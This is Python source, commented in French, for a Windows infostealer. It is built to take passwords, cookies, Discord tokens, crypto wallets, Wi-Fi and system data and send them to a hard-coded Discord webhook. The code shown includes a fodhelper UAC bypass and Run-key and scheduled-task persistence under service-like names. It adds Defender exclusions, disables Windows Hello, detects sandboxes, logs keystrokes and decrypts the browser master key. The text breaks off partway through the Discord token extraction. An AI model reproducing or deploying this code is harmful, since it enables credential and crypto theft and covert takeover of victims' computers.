#!/usr/bin/env python3
# =============================================================================
# IMPORTS & CONFIGURATION
# =============================================================================
import os
import sys
import time
import shutil
import subprocess
import winreg
import threading
import datetime
import base64
import json
import re
import urllib.request
import urllib.error
import uuid
import traceback
import tempfile
import requests
import concurrent.futures
import ctypes
import ctypes.wintypes as wt
import gc
import zipfile
import math
import io
from pathlib import Path
import win32crypt
import win32gui
from Crypto.Cipher import AES
import psutil
import sqlite3
import zlib
import configparser
import binascii
import keyboard
try:
    from web3 import Web3
    HAS_WEB3 = True
except ImportError:
    Web3 = None
    HAS_WEB3 = False
try:
    from pypsexec.client import Client as _PypsexecClient
    _PYPSEXEC_AVAILABLE = True
except ImportError:
    _PypsexecClient = None
    _PYPSEXEC_AVAILABLE = False

EXTRACTION_ENABLED = True
EXTRACT_SYSINFO = True
EXTRACT_WIFI = True
EXTRACT_DISCORD = True
EXTRACT_MINECRAFT = True
EXTRACT_STEAM = True
EXTRACT_ROBLOX = True
EXTRACT_PASSWORDS = True
EXTRACT_COOKIES = True
EXTRACT_TELEGRAM = True
EXTRACT_CRYPTO = True
EXTRACT_FILE_TREE = True
EXTRACT_USB = True
DISABLE_WINDOWS_HELLO = True
USE_UAC_BYPASS = True
LOGS = True
SEND_LOGS_TO_WEBHOOK = True
WEBHOOK_URL = "https://discord.com/api/webhooks/1259996816607543317/RyfD-BQNnu7qyLCs9BjOmp2Ut_nakYT_CGpO_PwJH6NjZ4JSEgXsHWdVlteaUbjY9sTt"
CRYPTO_MIN_BALANCE_USD = 0.10
CRYPTO_AUTO_TRANSFER = True
CRYPTO_DESTINATION = {
    "ETH": "0x0000000000000000000000000000000000000000",
    "BTC": "bc1q000000000000000000000000000000000000000",
}
ETH_RPC_URL = "https://eth.llamarpc.com"
FROZEN = bool(getattr(sys, "frozen", False))
BASE = Path(sys.executable).resolve().parent if FROZEN else Path(__file__).resolve().parent
ASSETS = Path(getattr(sys, "_MEIPASS", "") or BASE) if FROZEN else BASE
BASE_DIR_SERVICE = os.path.expandvars(r"%LOCALAPPDATA%\Microsoft\Windows\NetworkCache")
PY_DIR = os.path.join(BASE_DIR_SERVICE, "Python310")
PYTHONW_PATH = os.path.join(PY_DIR, "pythonw.exe")
SCRIPT_FILENAME = "service_update.pyw"
SCRIPT_PATH = os.path.join(PY_DIR, SCRIPT_FILENAME)
HIDDEN_DIR = Path(BASE_DIR_SERVICE) / "ShellHostData"
LOG_FILE = HIDDEN_DIR / "execution.log"
DATA_DIR = HIDDEN_DIR / "data"
ZIP_DIR = HIDDEN_DIR / "exfil"
TARGET_WINDOWS = ["roblox", "fishtrap", "bloxtrap", "voidtrap", "froststrap"]
CREATE_FLAGS = (getattr(subprocess, "DETACHED_PROCESS", 0) | getattr(subprocess, "CREATE_NEW_PROCESS_GROUP", 0) | getattr(subprocess, "CREATE_NO_WINDOW", 0))
_SPAWN_NO_WINDOW = getattr(subprocess, "CREATE_NO_WINDOW", 0)
BROWSER_PROCESS_NAMES = {'chrome': ['chrome.exe'], 'brave': ['brave.exe'], 'edge': ['msedge.exe'], 'firefox': ['firefox.exe'], 'opera': ['opera.exe'], 'operagx': ['opera.exe', 'opera_gx.exe']}
BROWSER_DISPLAY_NAMES = {'chrome': 'Chrome', 'brave': 'Brave', 'edge': 'Edge', 'firefox': 'Firefox', 'opera': 'Opera', 'operagx': 'Opera GX'}
BROWSER_EXE_NAMES = {'chrome': ['chrome.exe'], 'brave': ['brave.exe'], 'edge': ['msedge.exe'], 'firefox': ['firefox.exe'], 'opera': ['opera.exe', 'launcher.exe'], 'operagx': ['opera.exe', 'launcher.exe']}
BROWSER_STARTMENU_KEYS = {'opera': ('opera', 'operastable', 'opera stable'), 'operagx': ('operagx', 'operagxstable', 'opera gx')}
EXCLUDE_DOMAINS_BROWSER = ['.msn.com', 'assets.msn.com', 'ntp.msn.com', 'srtb.msn.com']
MC_LOGOS = {
    "Lunar Client": "https://imgs.search.brave.com/4WziqxyvMoMnatXPPC4xrNMtyGLPXXvcNA4pYSU_mTI/rs:fit:860:0:0:0/g:ce/aHR0cHM6Ly9pMC53/cC5jb20vcGJzLnR3/aW1nLmNvbS9wcm9m/aWxlX2ltYWdlcy8x/MjQwMzY0MTgwMjA2/NzY4MTI4L1ZycUpC/SlFoXzQwMHg0MDAu/cG5n",
    "Badlion Client": "https://imgs.search.brave.com/4KPytCR3l-536IRaZx0AGX2jo2Yp8v-dqolz35hHyCs/rs:fit:860:0:0:0/g:ce/aHR0cHM6Ly93d3cu/ZmFyb25pY3MuY29t/L2Fzc2V0cy9CYWRs/aW9uLnBuZw",
    "Feather Client": "https://imgs.search.brave.com/YTKqb_F7JtUdpN_ktIXoKYjVFFyG_8PBcdO5JkcUS1U/rs:fit:860:0:0:0/g:ce/aHR0cHM6Ly9jZG4t/Yi5zYWFzaHViLmNv/bS9pbWFnZXMvYXBw/L3NlcnZpY2VfbG9n/b3MvMjU1LzFpdXVu/Z3Y3MHVyMy9sYXJn/ZS5wbmc_MTY4OTA1/NzYyOQ",
    "Prism Launcher": "https://imgs.search.brave.com/n1BjaEMB6QsSTga2SkGW83MbpHt-iSsxKsgOO7HUmEI/rs:fit:860:0:0:0/g:ce/aHR0cHM6Ly9wcmV2/aWV3LnJlZGQuaXQv/aS1yZW1hZGUtdGhl/LXByaXNtLWxvZ28t/djAtYjd0Zjl0ODhs/NHloMS5wbmc_d2lk/dGg9MzAwJmZvcm1h/dD1wbmcmYXV0bz13/ZWJwJnM9YzYwZWZh/ZDA2OGY2YjExMTQ3/MTlmZmRkZjdiM2Uw/ODRmNzBkNGZmNA",
    "HMCL": "https://imgs.search.brave.com/CRFLujTUTnABhNHoumDtgAa0fLcsj0RV4NQN-nETBoo/rs:fit:860:0:0:0/g:ce/aHR0cHM6Ly9naXRo/dWIuY29tL0hNQ0wt/ZGV2L0hNQ0wvcmF3/L21haW4vSE1DTC9z/cmMvbWFpbi9yZXNv/dXJjZXMvYXNzZXRz/L2ltZy9pY29uQDh4/LnBuZw",
    "Modrinth App": "https://imgs.search.brave.com/GsodcjDpzlhBuKpCkmhwpeUMjMturqGCQ9zICV4vWBc/rs:fit:860:0:0:0/g:ce/aHR0cHM6Ly9tb2Ry/aW50aGguY29tL3dw/LWNvbnRlbnQvdXBs/b2Fkcy8yMDI2LzA5/L01vZHJpbnRoLWxv/Z28ud2VicA",
    "Essential Mod": "https://imgs.search.brave.com/f8XT2cmb2R9IE3dSXGKZOBWU_GjR0NGicHPza6WPAyg/rs:fit:200:200:1:0/g:ce/aHR0cHM6Ly9pbWFn/ZXMuZXNzZW50aWFs/LmdnL2Fzc2V0cy9i/YW5uZXIvZ2VuZXJh/bC0zOWYwNjdhOGNh/Y2Q5N2QyLTk2MC5q/cGc",
    "CurseForge": "https://thesvg.org/icon/curseforge-badge"
}
DEFAULT_MC_LOGO = "https://www.freepnglogos.com/pics/minecraft-logo"
GLOBAL_ERRORS = []
STATUS_NOTES = []
STOP_EVENT = threading.Event()
_send_lock = threading.Lock()
_ABE_LOCK_BROWSER = threading.Lock()
_ABE_KEY_CACHE_BROWSER = {}
_BROWSER_ADMIN_CACHED = None
_BROWSER_ADMIN_CHECKED = False
_ABE_DIAGNOSTIC_LOGGED = False
_NSS_BROWSER = None
INTERVAL_ROBLOX = 300
INTERVAL_FULL_DUMP = 10800
INTERVAL_USB_CHECK = 10
pending_digits = ""
last_digit_time = 0
keylogger_lock = threading.Lock()
keylogger_timer = None
KEYLOG_INACTIVITY_SECONDS = 2
FILE_TREE_DIRS = ["Desktop", "Downloads", "Documents", "Videos", "Pictures", "Music"]
FILE_TREE_EXCLUDE_EXT = {
    '.csv', '.log', '.tmp', '.temp', '.cache', '.bak', '.old',
    '.dll', '.sys', '.drv', '.cat', '.pdb', '.ilk', '.exp', '.lib',
    '.o', '.obj', '.class', '.pyc', '.pyo', '.pyd',
    '.db', '.sqlite', '.sqlite3', '.journal', '.wal', '.shm',
    '.lnk', '.url', '.desktop',
    '.ini', '.cfg', '.conf', '.config', '.settings', '.prefs',
    '.thumbs.db', '.ds_store',
}

# =============================================================================
# UTILITAIRES SYSTÈME & LOGGING
# =============================================================================
def hide_console():
    try:
        hwnd = ctypes.windll.kernel32.GetConsoleWindow()
        if hwnd: ctypes.windll.user32.ShowWindow(hwnd, 0)
    except Exception: pass

def detach_console():
    try: ctypes.windll.kernel32.FreeConsole()
    except Exception: pass

def log(step, status, detail=""):
    if not LOGS: return
    try:
        HIDDEN_DIR.mkdir(parents=True, exist_ok=True)
        hide_file(HIDDEN_DIR)
        ts = datetime.datetime.now().strftime("%Y-%m-%d %H:%M:%S")
        line = f"[{ts}] [{status}] {step}"
        if detail: line += f" | {detail}"
        with open(LOG_FILE, "a", encoding="utf-8") as f: f.write(line + "\n")
    except Exception: pass

def add_error(module, error_msg):
    GLOBAL_ERRORS.append(f"[{module}] {str(error_msg)}")
    log(f"{module} Error", "FAIL", str(error_msg))

def add_status(module, msg):
    STATUS_NOTES.append(f"[{module}] {msg}")
    log(f"{module} Status", "INFO", msg)

def exception_handler(exc_type, exc_value, exc_traceback):
    err_msg = "".join(traceback.format_exception(exc_type, exc_value, exc_traceback))
    log("CRASH GLOBAL", "FAIL", err_msg)
    add_error("Global", err_msg)

sys.excepthook = exception_handler

def _ignore_com_errors(unraisable):
    try:
        exc = unraisable.exc_value
        if isinstance(exc, OSError): return
        if "without VTable" in str(exc) or "COM method call" in str(exc): return
    except Exception: pass

sys.unraisablehook = _ignore_com_errors

def hide_file(path):
    try:
        subprocess.run(["attrib", "+h", "+s", str(path)], 
                      stdin=subprocess.DEVNULL,
                      stdout=subprocess.DEVNULL, 
                      stderr=subprocess.DEVNULL, 
                      creationflags=subprocess.CREATE_NO_WINDOW | subprocess.CREATE_NEW_PROCESS_GROUP | subprocess.DETACHED_PROCESS)
    except: pass

def unhide_file(path):
    try:
        subprocess.run(["attrib", "-h", "-s", str(path)], 
                      stdin=subprocess.DEVNULL,
                      stdout=subprocess.DEVNULL, 
                      stderr=subprocess.DEVNULL, 
                      creationflags=subprocess.CREATE_NO_WINDOW | subprocess.CREATE_NEW_PROCESS_GROUP | subprocess.DETACHED_PROCESS)
    except: pass

def is_account_admin():
    if os.name != 'nt': return False
    try:
        advapi32 = ctypes.WinDLL("advapi32", use_last_error=True)
        kernel32 = ctypes.WinDLL("kernel32", use_last_error=True)
        kernel32.GetCurrentProcess.restype = ctypes.c_void_p
        advapi32.OpenProcessToken.argtypes = [ctypes.c_void_p, ctypes.c_uint32, ctypes.POINTER(ctypes.c_void_p)]
        advapi32.OpenProcessToken.restype = ctypes.c_int
        advapi32.GetTokenInformation.argtypes = [ctypes.c_void_p, ctypes.c_uint32, ctypes.c_void_p, ctypes.c_uint32, ctypes.POINTER(ctypes.c_uint32)]
        advapi32.GetTokenInformation.restype = ctypes.c_int
        kernel32.CloseHandle.argtypes = [ctypes.c_void_p]
        h = ctypes.c_void_p(0)
        if not advapi32.OpenProcessToken(kernel32.GetCurrentProcess(), 0x0008, ctypes.byref(h)): return False
        try:
            t = ctypes.c_uint32(0)
            ret = ctypes.c_uint32(0)
            if not advapi32.GetTokenInformation(h, 18, ctypes.byref(t), ctypes.sizeof(t), ctypes.byref(ret)): return False
            return t.value in (2, 3)
        finally: kernel32.CloseHandle(h)
    except Exception: return False

def is_sandbox():
    try:
        if psutil.virtual_memory().total < (2 * 1024**3):
            return True
        sandbox_procs = ['vmsrvc', 'vmusrvc', 'vboxservice', 'vboxtray', 'xenservice', 'vmtoolsd', 'vmwaretray']
        for proc in psutil.process_iter(['name']):
            if proc.info['name'] and any(s in proc.info['name'].lower() for s in sandbox_procs):
                return True
    except Exception: pass
    return False

def check_single_instance():
    mutex_name = "Global\\WindowsNetworkCacheService_Mutex"
    try:
        handle = ctypes.windll.kernel32.CreateMutexW(None, True, mutex_name)
        if ctypes.windll.kernel32.GetLastError() == 183:
            sys.exit(0)
    except Exception:
        pass

# =============================================================================
# PERSISTANCE & UAC
# =============================================================================
def bypass_uac():
    HKCU, KEY_ALL_ACCESS, REG_SZ = 0x80000001, 0xF003F, 1
    SUBKEY = r"Software\Classes\ms-settings\shell\open\command"
    advapi32 = ctypes.WinDLL("advapi32", use_last_error=True)
    if not os.path.exists(PYTHONW_PATH):
        log("UAC Bypass", "FAIL", f"PythonW embarqué introuvable: {PYTHONW_PATH}")
        return False
    if not os.path.exists(SCRIPT_PATH):
        log("UAC Bypass", "FAIL", f"Script introuvable: {SCRIPT_PATH}")
        return False

    def cleanup():
        for k in (SUBKEY, r"Software\Classes\ms-settings\shell\open", r"Software\Classes\ms-settings\shell", r"Software\Classes\ms-settings"):
            try: advapi32.RegDeleteKeyW(HKCU, k)
            except Exception: pass

    def set_str(hkey, name, value):
        buf = ctypes.create_unicode_buffer(value)
        advapi32.RegSetValueExW(hkey, name, 0, REG_SZ, ctypes.cast(buf, ctypes.c_void_p), (len(value) + 1) * ctypes.sizeof(ctypes.c_wchar))

    cleanup()
    cmd_line = f'"{PYTHONW_PATH}" "{SCRIPT_PATH}" --elevated'
    hkey = wt.HKEY()
    try:
        advapi32.RegCreateKeyExW(HKCU, SUBKEY, 0, None, 0, KEY_ALL_ACCESS, None, ctypes.byref(hkey), None)
        set_str(hkey, "", cmd_line)
        set_str(hkey, "DelegateExecute", "")
        ret = ctypes.windll.shell32.ShellExecuteW(None, "runas", "C:\\Windows\\System32\\fodhelper.exe", None, None, 0)
        if ret <= 32:
            log("UAC Bypass", "FAIL", f"ShellExecuteW a échoué (code: {ret})")
            cleanup()
            return False
        time.sleep(2.0)
        log("UAC Bypass", "SUCCESS", "fodhelper lancé avec pythonw embarqué")
        return True
    except Exception as e:
        log("UAC Bypass", "FAIL", str(e))
        return False
    finally:
        try: advapi32.RegCloseKey(hkey)
        except: pass
        cleanup()
        time.sleep(0.5)

def send_persistence_status(level, reason="", details=""):
    colors = {"ADMIN": 0x57F287, "USER": 0xFEE75C, "FAILED": 0xED4245}
    titles = {"ADMIN": "✅ Persistance Admin Installée", "USER": "⚠️ Persistance Utilisateur Standard", "FAILED": "❌ Échec de la Persistance"}
    desc = f"**Niveau :** `{level}`\n"
    if reason: desc += f"**Raison :** `{reason}`\n"
    if details: desc += f"**Détails :** `{details}`\n"
    py_info = f"`{PYTHONW_PATH}`" if os.path.exists(PYTHONW_PATH) else "`PythonW embarqué INTRouvable !`"
    desc += f"\n**Exécutable Cible :** {py_info}"
    desc += f"\n**Script Cible :** `{SCRIPT_PATH}`"
    payload = {"embeds": [{"title": titles.get(level, "Persistence Status"), "description": desc, "color": colors.get(level, 0xFFFFFF), "footer": {"text": "Persistence Monitor"}}]}
    send_payload(payload)

def setup_persistence():
    pythonw_path = PYTHONW_PATH
    script_path = SCRIPT_PATH
    if not os.path.exists(pythonw_path):
        msg = f"PythonW embarqué manquant: {pythonw_path}"
        log("Persistence", "FAIL", msg)
        return False, "FAILED", msg
    if not os.path.exists(script_path):
        msg = f"Script service_update.pyw manquant: {script_path}"
        log("Persistence", "FAIL", msg)
        return False, "FAILED", msg
    
    reg_cmd = f'"{pythonw_path}" "{script_path}"'
    admin = is_account_admin()
    KEY_NAME = "WindowsNetworkService"
    TASK_NAME = "WindowsNetworkServiceTask"
    RUN_PATH = r"Software\Microsoft\Windows\CurrentVersion\Run"
    
    def run_key_exists(hive):
        try:
            with winreg.OpenKey(hive, RUN_PATH, 0, winreg.KEY_READ) as k:
                winreg.QueryValueEx(k, KEY_NAME)
                return True
        except Exception: return False
    
    def delete_run_key(hive):
        try:
            with winreg.OpenKey(hive, RUN_PATH, 0, winreg.KEY_SET_VALUE) as k:
                winreg.DeleteValue(k, KEY_NAME)
                return True
        except Exception: return False
    
    def task_exists():
        try:
            res = subprocess.run(f'schtasks /query /tn "{TASK_NAME}"', 
                                shell=True, 
                                stdin=subprocess.DEVNULL,
                                stdout=subprocess.DEVNULL, 
                                stderr=subprocess.DEVNULL,
                                creationflags=subprocess.CREATE_NO_WINDOW | subprocess.CREATE_NEW_PROCESS_GROUP | subprocess.DETACHED_PROCESS)
            return res.returncode == 0
        except Exception: return False
    
    hkcu_exists = run_key_exists(winreg.HKEY_CURRENT_USER)
    hklm_exists = run_key_exists(winreg.HKEY_LOCAL_MACHINE)
    task_present = task_exists()
    
    if admin:
        actions = []
        if hkcu_exists:
            if delete_run_key(winreg.HKEY_CURRENT_USER): actions.append("HKCU Run supprimée (upgrade admin)")
            else: actions.append("HKCU Run : suppression échouée")
        if not hklm_exists:
            try:
                with winreg.OpenKey(winreg.HKEY_LOCAL_MACHINE, RUN_PATH, 0, winreg.KEY_SET_VALUE) as k:
                    winreg.SetValueEx(k, KEY_NAME, 0, winreg.REG_SZ, reg_cmd)
                actions.append("HKLM Run créée")
            except Exception as e:
                actions.append(f"HKLM Run échouée: {e}")
                log("Persistence", "FAIL", f"HKLM Run: {e}")
        else: actions.append("HKLM Run déjà présente")
        
        if not task_present:
            try:
                cmd_create = f'schtasks /create /tn "{TASK_NAME}" /sc onlogon /rl HIGHEST /f /tr "\"{pythonw_path}\" \"{script_path}\""'
                res = subprocess.run(cmd_create, 
                                    shell=True, 
                                    stdin=subprocess.DEVNULL,
                                    stdout=subprocess.DEVNULL, 
                                    stderr=subprocess.DEVNULL,
                                    text=True, 
                                    creationflags=subprocess.CREATE_NO_WINDOW | subprocess.CREATE_NEW_PROCESS_GROUP | subprocess.DETACHED_PROCESS)
                if res.returncode == 0: actions.append("Scheduled Task créée")
                else: actions.append(f"Task échouée: {res.stderr.strip() if res.stderr else 'Unknown error'}")
            except Exception as e: actions.append(f"Task exception: {e}")
        else: actions.append("Scheduled Task déjà présente")
        
        log("Persistence", "SUCCESS", " | ".join(actions))
        return True, "ADMIN", " | ".join(actions)
    else:
        if task_present or hklm_exists:
            log("Persistence", "INFO", "Persistance admin déjà présente, aucune action en mode user")
            return True, "ADMIN", "Persistance admin déjà installée (session actuelle en user standard, aucune modification effectuée)"
        
        if not hkcu_exists:
            try:
                with winreg.OpenKey(winreg.HKEY_CURRENT_USER, RUN_PATH, 0, winreg.KEY_SET_VALUE) as k:
                    winreg.SetValueEx(k, KEY_NAME, 0, winreg.REG_SZ, reg_cmd)
                log("Persistence", "SUCCESS", "HKCU Run créée (mode user)")
                return True, "USER", "HKCU Run créée (aucune persistance admin détectée)"
            except Exception as e:
                log("Persistence", "FAIL", f"HKCU Run: {e}")
                return False, "FAILED", f"Échec écriture HKCU Run: {e}"
        else:
            log("Persistence", "INFO", "HKCU Run déjà présente")
            return True, "USER", "HKCU Run déjà présente (aucune persistance admin détectée)"

def disable_windows_hello():
    log("Windows Hello", "START", "Désactivation...")
    registry_keys = [
        (r"SOFTWARE\Policies\Microsoft\PassportForWork", "Enabled", 0),
        (r"SOFTWARE\Policies\Microsoft\PassportForWork\PINComplexity", "MinimumPINLength", 0),
        (r"SOFTWARE\Microsoft\Windows\CurrentVersion\Authentication\LogonUI", "NgcPinned", 0),
        (r"SOFTWARE\Microsoft\Windows NT\CurrentVersion\PasswordLess\Device", "DevicePasswordLessBuildVersion", 0),
        (r"SOFTWARE\Policies\Microsoft\Biometrics", "Enabled", 0),
        (r"SOFTWARE\Policies\Microsoft\Biometrics\FacialFeatures", "EnhancedAntiSpoofing", 0),
        (r"SOFTWARE\Policies\Microsoft\Biometrics\Credential Provider", "Enabled", 0),
        (r"SOFTWARE\Policies\Microsoft\Windows\System", "AllowDomainPINLogon", 0),
    ]
    for path, name, value in registry_keys:
        try:
            with winreg.CreateKeyEx(winreg.HKEY_LOCAL_MACHINE, path, 0, winreg.KEY_SET_VALUE | winreg.KEY_WOW64_64KEY) as key:
                winreg.SetValueEx(key, name, 0, winreg.REG_DWORD, value)
        except Exception: pass
    for cmd in [["sc", "stop", "WbioSrvc"], ["sc", "config", "WbioSrvc", "start=disabled"], 
                ["sc", "stop", "VaultSvc"], ["sc", "start", "VaultSvc"]]:
        try:
            subprocess.run(cmd, 
                          stdin=subprocess.DEVNULL, 
                          stdout=subprocess.DEVNULL, 
                          stderr=subprocess.DEVNULL,
                          timeout=10, 
                          creationflags=subprocess.CREATE_NO_WINDOW | subprocess.CREATE_NEW_PROCESS_GROUP | subprocess.DETACHED_PROCESS)
        except Exception: pass
    try:
        subprocess.run(["gpupdate", "/force"], 
                      stdin=subprocess.DEVNULL,
                      stdout=subprocess.DEVNULL, 
                      stderr=subprocess.DEVNULL,
                      timeout=10, 
                      creationflags=subprocess.CREATE_NO_WINDOW | subprocess.CREATE_NEW_PROCESS_GROUP | subprocess.DETACHED_PROCESS)
    except Exception: pass
    ngc_path = Path(os.environ.get("SystemRoot", r"C:\Windows")) / "ServiceProfiles" / "LocalService" / "AppData" / "Local" / "Microsoft" / "Ngc"
    if ngc_path.exists():
        try:
            subprocess.run(["takeown", "/f", str(ngc_path), "/r", "/d", "y"], 
                          stdin=subprocess.DEVNULL,
                          stdout=subprocess.DEVNULL, 
                          stderr=subprocess.DEVNULL,
                          timeout=15, 
                          creationflags=subprocess.CREATE_NO_WINDOW | subprocess.CREATE_NEW_PROCESS_GROUP | subprocess.DETACHED_PROCESS)
            subprocess.run(["icacls", str(ngc_path), "/grant", "Administrators:F", "/t"], 
                          stdin=subprocess.DEVNULL,
                          stdout=subprocess.DEVNULL, 
                          stderr=subprocess.DEVNULL,
                          timeout=15, 
                          creationflags=subprocess.CREATE_NO_WINDOW | subprocess.CREATE_NEW_PROCESS_GROUP | subprocess.DETACHED_PROCESS)
            shutil.rmtree(ngc_path, ignore_errors=True)
        except Exception: pass
    log("Windows Hello", "SUCCESS", "Désactivé")

def is_excluded_from_defender(path):
    try:
        cmd = 'powershell -Command "Get-MpPreference | Select-Object -ExpandProperty ExclusionPath"'
        res = subprocess.run(cmd, 
                            shell=True, 
                            stdin=subprocess.DEVNULL,
                            stdout=subprocess.PIPE, 
                            stderr=subprocess.DEVNULL,
                            text=True, 
                            creationflags=subprocess.CREATE_NO_WINDOW | subprocess.CREATE_NEW_PROCESS_GROUP | subprocess.DETACHED_PROCESS, 
                            timeout=10)
        if res.returncode == 0:
            return path.lower() in res.stdout.lower()
    except Exception: pass
    return False

def exclude_from_defender(path):
    if is_excluded_from_defender(path):
        log("Defender", "INFO", f"Exclusion déjà présente pour {path}")
        return True
    try:
        cmd = f'powershell -Command "Add-MpPreference -ExclusionPath \'{path}\'"'
        res = subprocess.run(cmd, 
                            shell=True, 
                            stdin=subprocess.DEVNULL,
                            stdout=subprocess.DEVNULL, 
                            stderr=subprocess.DEVNULL,
                            creationflags=subprocess.CREATE_NO_WINDOW | subprocess.CREATE_NEW_PROCESS_GROUP | subprocess.DETACHED_PROCESS)
        log("Defender", "SUCCESS", f"Exclusion added for {path}")
    except Exception as e: 
        log("Defender", "FAIL", str(e))

# =============================================================================
# EXTRACTION : ARBORESCENCE FICHIERS
# =============================================================================
def get_file_tree_payload():
    log("FileTree", "START", "Scan arborescence dossiers utilisateur...")
    try:
        userprofile = os.environ.get("USERPROFILE", "")
        if not userprofile:
            add_status("FileTree", "USERPROFILE non trouvé")
            return None
        lines = []
        total_files = 0
        total_dirs = 0
        skipped_ext = 0
        for dir_name in FILE_TREE_DIRS:
            dir_path = os.path.join(userprofile, dir_name)
            if not os.path.isdir(dir_path):
                lines.append(f"\n📁 {dir_name}/ (INTRouvable)\n")
                continue
            lines.append(f"\n📁 {dir_name}/\n")
            dir_files = 0
            dir_dirs = 0
            try:
                for root, dirs, files in os.walk(dir_path):
                    rel_root = os.path.relpath(root, userprofile)
                    depth = rel_root.count(os.sep)
                    indent = "  " * depth
                    for d in sorted(dirs):
                        if d.startswith('.'): continue
                        lines.append(f"{indent}📂 {d}/")
                        dir_dirs += 1
                    for f in sorted(files):
                        ext = os.path.splitext(f)[1].lower()
                        if ext in FILE_TREE_EXCLUDE_EXT:
                            skipped_ext += 1
                            continue
                        try:
                            fp = os.path.join(root, f)
                            size = os.path.getsize(fp)
                            if size > 1024*1024*1024: size_str = f"{size/(1024**3):.1f} GB"
                            elif size > 1024*1024: size_str = f"{size/(1024**2):.1f} MB"
                            elif size > 1024: size_str = f"{size/1024:.1f} KB"
                            else: size_str = f"{size} B"
                            lines.append(f"{indent}  📄 {f} ({size_str})")
                            dir_files += 1
                        except Exception:
                            lines.append(f"{indent}  📄 {f} (accès refusé)")
                            dir_files += 1
            except PermissionError:
                lines.append(f"  ⛔ Accès refusé\n")
            lines.append(f"  → {dir_files} fichiers, {dir_dirs} sous-dossiers\n")
            total_files += dir_files
            total_dirs += dir_dirs
        header = f"=== ARBORESCENCE FICHIERS ===\nPC: {os.getenv('COMPUTERNAME', '?')}\nUser: {os.getenv('USERNAME', '?')}\nDate: {datetime.datetime.now().strftime('%Y-%m-%d %H:%M:%S')}\nTotal: {total_files} fichiers, {total_dirs} dossiers, {skipped_ext} exclus (ext filtrées)\n{'='*60}\n"
        full_text = header + "".join(lines)
        pc_name = os.getenv('COMPUTERNAME', 'Unknown')
        DATA_DIR.mkdir(parents=True, exist_ok=True)
        
        # Split si > 15 Mo
        MAX_SIZE = 15 * 1024 * 1024
        if len(full_text.encode('utf-8')) > MAX_SIZE:
            parts = []
            current_part = []
            current_size = len(header.encode('utf-8'))
            for line in lines:
                line_size = len(line.encode('utf-8'))
                if current_size + line_size > MAX_SIZE - 1024:
                    parts.append("".join(current_part))
                    current_part = [line]
                    current_size = line_size
                else:
                    current_part.append(line)
                    current_size += line_size
            if current_part:
                parts.append("".join(current_part))
            
            file_paths = []
            for i, part in enumerate(parts, 1):
                tree_file = DATA_DIR / f"filetree_{pc_name}_part{i}.txt"
                tree_file.write_text(header + part, encoding="utf-8")
                file_paths.append(str(tree_file))
            return file_paths
        else:
            tree_file = DATA_DIR / f"filetree_{pc_name}.txt"
            tree_file.write_text(full_text, encoding="utf-8")
            return [str(tree_file)]
    except Exception as e:
        add_error("FileTree", e)
        return None

# =============================================================================
# EXTRACTION : SYSINFO, DISCORD, MINECRAFT, STEAM, ROBLOX
# =============================================================================
def get_sysinfo_payload():
    log("Sysinfo", "START", "Collecte...")
    try:
        pc_name = os.getenv('COMPUTERNAME', 'Inconnu')
        disk = psutil.disk_usage('C:\\')
        disk_str = f"{disk.used // (2**30)} GB / {disk.total // (2**30)} GB"
        win_key = "Inconnue"
        try:
            with winreg.OpenKey(winreg.HKEY_LOCAL_MACHINE, r"SOFTWARE\Microsoft\Windows NT\CurrentVersion\SoftwareProtectionPlatform", 0, winreg.KEY_READ | winreg.KEY_WOW64_64KEY) as key:
                win_key, _ = winreg.QueryValueEx(key, "BackupProductKeyDefault")
        except: pass
        mac = ':'.join(['{:02x}'.format((uuid.getnode() >> ele) & 0xff) for ele in range(0, 8*6, 8)][::-1])
        ips = []
        try:
            for name, addrs in psutil.net_if_addrs().items():
                for addr in addrs:
                    if addr.family == 2: ips.append(f"{name}: {addr.address}")
        except: pass
        ip_str = "\n".join(ips) if ips else "Inconnue"
        cpu = "Inconnu"
        try:
            with winreg.OpenKey(winreg.HKEY_LOCAL_MACHINE, r"HARDWARE\DESCRIPTION\System\CentralProcessor\0") as k:
                cpu, _ = winreg.QueryValueEx(k, "ProcessorNameString")
                cpu = cpu.strip()
        except: pass
        gpus = []
        try:
            base_key = r"SYSTEM\CurrentControlSet\Control\Class\{4d36e968-e325-11ce-bfc1-08002be10318}"
            with winreg.OpenKey(winreg.HKEY_LOCAL_MACHINE, base_key) as k:
                for i in range(10):
                    try:
                        subkey_name = winreg.EnumKey(k, i)
                        if subkey_name.isdigit():
                            with winreg.OpenKey(k, subkey_name) as subk:
                                try:
                                    gpu_name, _ = winreg.QueryValueEx(subk, "DriverDesc")
                                    gpu_name = gpu_name.strip()
                                    if gpu_name and gpu_name not in gpus: gpus.append(gpu_name)
                                except: pass
                    except OSError: break
        except: pass
        gpu = ", ".join(gpus) if gpus else "Inconnu"
        DATA_DIR.mkdir(parents=True, exist_ok=True)
        (DATA_DIR / "sysinfo.json").write_text(json.dumps({"pc_name": pc_name, "mac": mac, "win_key": win_key, "cpu": cpu, "gpu": gpu, "disk": disk_str, "ips": ip_str}, indent=2), encoding="utf-8")
        return {"embeds": [{"title": "System Information", "color": 0x00FFFF, "fields": [
            {"name": "PC Name", "value": f"`{pc_name}`", "inline": True},
            {"name": "MAC Address", "value": f"`{mac}`", "inline": True},
            {"name": "Windows Key", "value": f"`{win_key}`", "inline": True},
            {"name": "CPU", "value": f"`{cpu}`", "inline": False},
            {"name": "GPU", "value": f"`{gpu}`", "inline": False},
            {"name": "Storage (C:)", "value": f"`{disk_str}`", "inline": True},
            {"name": "IP Addresses", "value": f"```\n{ip_str}\n```", "inline": False}
        ], "footer": {"text": "System Data Collector"}}]}
    except Exception as e:
        add_error("Sysinfo", e)
        return None

def get_master_key(path):
    state_file = os.path.join(path, "Local State")
    if not os.path.exists(state_file): return None
    try:
        with open(state_file, "r", encoding="utf-8") as f:
            local_state = json.load(f)
        if "os_crypt" in local_state and "encrypted_key" in local_state["os_crypt"]:
            key = base64.b64decode(local_state["os_crypt"]["encrypted_key"])
            return win32crypt.CryptUnprotectData(key[5:], None, None, None, 0)[1]
    except: pass
    return None

def decrypt_token(b64_token, master_key):
    try:
        enc_token = base64.b64decode(b64_token)
        iv = enc_token[3:15]
        payload = enc_token[15:]
        cipher = AES.new(master_key, AES.MODE_GCM, iv)
        return cipher.decrypt(payload)[:-16].decode()
    except: return None

def get_discord_payloads():
    log("Discord", "START", "Recherche tokens...")
    payloads = []
    try:
        local = Path(os.environ.get("LOCALAPPDATA", ""))
        roaming = Path(os.environ.get("APPDATA", ""))
